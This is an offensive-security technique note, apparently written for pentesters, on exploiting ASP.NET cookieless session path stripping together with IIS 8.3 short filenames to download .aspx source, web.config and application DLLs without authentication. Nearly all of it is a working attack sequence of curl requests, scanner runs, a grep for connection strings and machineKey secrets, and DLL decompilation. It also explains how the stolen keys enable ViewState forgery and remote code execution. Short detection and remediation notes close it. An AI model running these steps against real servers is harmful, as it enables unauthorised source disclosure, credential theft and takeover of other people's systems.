# IIS ASP.NET Cookieless Session + 8.3 Short Filename Source Disclosure

## Overview

ASP.NET "cookieless sessions" embed session token in URL path segment. `/(S(TOKEN))/` stripped by ASP.NET runtime before forwarding. Combined with IIS 8.3 short filename support → path confusion → unauth download of `.aspx` source and `.dll` binaries as raw static content instead of executed by ASP.NET.

**Type:** Path confusion via cookieless session tokens → IIS 8.3 disclosure
**Severity:** P2 — source disclosure, `web.config` secrets, downloadable binaries
**Affected:** IIS + ASP.NET with cookieless session path processing

---

## Indicators of Vulnerability

- IIS + ASP.NET target
- Requests to `/(S(x))/` return `200 OK` not `404`
- Server responds to 8.3 patterns (URLs with `~1`) non-`404`

---

## How It Works

**Behavior 1 — ASP.NET Cookieless Session Path Stripping:**
`SessionStateModule` strips `/(S(XXXXXXXX))/` from URL pre-routing. Stripping at ASP.NET pipeline, before IIS static handlers → window where original URL constructs filesystem path for static serving.

**Behavior 2 — IIS 8.3 Short Filename Support:**
NTFS maps short → full:
```
GLOBAL~1.ASA → Global.asax
DEFAUL~1.ASP → Default.aspx
WEB~1.CON    → Web.config
```

**Combined:** ASP.NET strips session token, IIS resolves short name, file served as raw static content.

---

## Example Requests and Responses

### Step 1: Confirm Cookieless Session Processing

```http
GET /(S(x))/ HTTP/1.1
Host: target.example.com
```

```bash
curl -sk "https://target.example.com/(S(x))/"
# 200 serving app content (not 404) confirms active
```

### Step 2: Enumerate 8.3 Short Filenames

```bash
java -jar iis_shortname_scanner.jar 2 20 https://target.example.com/
python3 shortname_scanner.py -u https://target.example.com/
```

Output:
```
Found: DEFAUL~1.ASP*   → Default.aspx
Found: WEB~1.CON*      → Web.config
Found: GLOBAL~1.ASA*   → Global.asax
Found: SOURCE~1.CS*    → .cs source file
```

Trailing `*` = prefix found, full ext unknown — brute `.aspx`, `.asp`, `.cs`, `.config`.

### Step 3: Download Protected Files

```http
GET /(S(x))/DEFAUL~1.ASPX HTTP/1.1
Host: target.example.com
```

```bash
curl -sk "https://target.example.com/(S(x))/DEFAUL~1.ASPX" -o default_source.aspx
curl -sk "https://target.example.com/(S(x))/WEB~1.CON" -o web.config
curl -sk "https://target.example.com/(S(x))/bin/APPNAM~1.DLL" -o app.dll
```

### Step 4: Extract Secrets

```bash
grep -i "connectionString\|password\|apiKey\|secret\|appSettings\|machineKey\|validationKey" web.config
```

`web.config` commonly contains: DB connection strings, API keys, ASP.NET encryption keys (`machineKey`, `validationKey`) → ViewState forgery, deserialization.

### Step 5: Decompile DLLs

```bash
ilspycmd -p -o ./decompiled/ app.dll
```

---

## Validation

```bash
curl -sk "https://target.example.com/(S(x))/DEFAUL~1.ASPX" | head -5
# Verify .aspx served as source (look for <%@ Page markers)

curl -sk "https://target.example.com/(S(x))/WEB~1.CON" | head -5
# Verify web.config served (look for XML <configuration>)

curl -sk "https://target.example.com/(S(x))/bin/APPNAM~1.DLL" | xxd | head -2
# Verify DLL binary (MZ header)
```

| File Type | Capability |
|-----------|-----------|
| `Web.config` | DB creds, API keys, ASP.NET encryption keys → ViewState forgery, auth bypass |
| `*.aspx` source | Business logic, routing, hidden endpoints |
| `*.dll` binaries | Decompilable source, hardcoded secrets |
| `Global.asax` | App startup, event handlers, auth hooks |

`machineKey`/`validationKey` particularly severe: signs ViewState + auth tickets → forged requests, priv esc, RCE via deserialized ViewState.

---

## Key Takeaways

- **Two conditions required:** cookieless session path stripping + 8.3 short filename support. Both IIS/Windows defaults in older configs.
- **Session token value irrelevant** — any value (including `x`) triggers stripping. No auth required.
- **8.3 names persist after feature disabled** — disabling generation doesn't remove existing names; FS rebuild required.
- **Detection:** logs matching `/\(S\([a-zA-Z0-9]+\)\)/` + tildes; `.aspx` responses with `Content-Type: text/plain`; DLL downloads from `/bin/`.
- **Remediation:** disable cookieless (`<sessionState cookieless="false" />`), disable 8.3 (`fsutil behavior set disable8dot3 1`), `<requestFiltering>` deny `~`.
